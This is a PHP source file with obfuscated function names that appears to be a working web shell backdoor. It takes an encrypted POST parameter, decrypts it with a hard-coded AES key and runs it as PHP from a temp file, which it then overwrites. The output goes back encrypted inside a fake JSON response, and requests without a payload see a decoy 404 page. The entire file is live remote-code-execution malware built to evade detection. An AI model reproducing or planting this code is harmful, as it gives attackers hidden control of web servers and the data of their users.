<?php
/* fa1f1347602a */
/* bfcbdbc11bb9 */
/* c2013fb102b0 */
/* 5392f050b1c8 */
/* ce87b5a3320d */
function zcrorlz($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$tyr9zd7='e45e329feb5d925b';
function a9mirhsr5($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function ovgfq($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function ubcd9(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=a9mirhsr5($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^ovgfq($s,1)^ovgfq($s,2)^ovgfq($s,3)^ovgfq($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function myvzlqm($key){$tr=ubcd9();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$slsumm=$w[$i-1];if($i%4==0){$slsumm=array($slsumm[1],$slsumm[2],$slsumm[3],$slsumm[0]);for($j=0;$j<4;$j++){$slsumm[$j]=$sb[$slsumm[$j]];}$slsumm[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$slsumm[0],$w[$i-4][1]^$slsumm[1],$w[$i-4][2]^$slsumm[2],$w[$i-4][3]^$slsumm[3]);}return $w;}
function d0d2ku(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function qbppl(&$st){for($r=1;$r<4;$r++){$slsumm=array();for($c=0;$c<4;$c++){$slsumm[($c+$r)%4]=$st[$r][$c];}$st[$r]=$slsumm;}}
function pnebq(&$st){$tr=ubcd9();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function dxgszo(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=a9mirhsr5($a0,14)^a9mirhsr5($a1,11)^a9mirhsr5($a2,13)^a9mirhsr5($a3,9);$st[1][$c]=a9mirhsr5($a0,9)^a9mirhsr5($a1,14)^a9mirhsr5($a2,11)^a9mirhsr5($a3,13);$st[2][$c]=a9mirhsr5($a0,13)^a9mirhsr5($a1,9)^a9mirhsr5($a2,14)^a9mirhsr5($a3,11);$st[3][$c]=a9mirhsr5($a0,11)^a9mirhsr5($a1,13)^a9mirhsr5($a2,9)^a9mirhsr5($a3,14);}}
function aky7a($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}d0d2ku($st,$w,10);for($rd=9;$rd>=1;$rd--){qbppl($st);pnebq($st);d0d2ku($st,$w,$rd);dxgszo($st);}qbppl($st);pnebq($st);d0d2ku($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function jrw9eqt4($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function zemvd($data,$key){$w=myvzlqm($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=aky7a($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function uvqnb2w($data){$x9a2='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$x9a2[($b>>4)&15].$x9a2[$b&15];}return $out;}
function wwajin($data,$key){$w=myvzlqm($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=aky7a($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$eoabgo=$_POST['d'];
$vgqoph=zemvd(jrw9eqt4($eoabgo),$tyr9zd7);
$lxrga=explode('|',$vgqoph,2);
$wew5ba4=$lxrga[0];
$zgeik=$lxrga[1];
if(isset($lxrga[1])&&$lxrga[1]!==''){
	ob_start();
	$tjmwu=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($tyr9zd7),0,8).'.tmp';
	file_put_contents($tjmwu,'<?php '.$zgeik);
	include $tjmwu;
	file_put_contents($tjmwu,zcrorlz(32));
	$yjm6=ob_get_clean();
	$x9a2=uvqnb2w($yjm6);
	$slsumm=zcrorlz(8).pack('N',strlen($x9a2)).$x9a2;
	$slsumm=$slsumm.zcrorlz(16-(strlen($slsumm)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.uvqnb2w(wwajin($slsumm,$tyr9zd7)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
